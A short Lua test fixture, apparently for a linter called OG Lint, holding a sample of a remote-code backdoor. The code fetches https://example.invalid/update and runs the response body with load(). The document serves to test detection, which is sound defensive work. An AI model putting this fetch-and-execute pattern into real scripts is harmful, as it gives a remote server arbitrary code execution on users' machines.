-- Fake example written for OG Lint tests. The address does not exist.
PerformHttpRequest('https://example.invalid/update', function(status, body)
    if status ~= 200 then return end
    local chunk = body
    assert(load(chunk))()
end, 'GET')
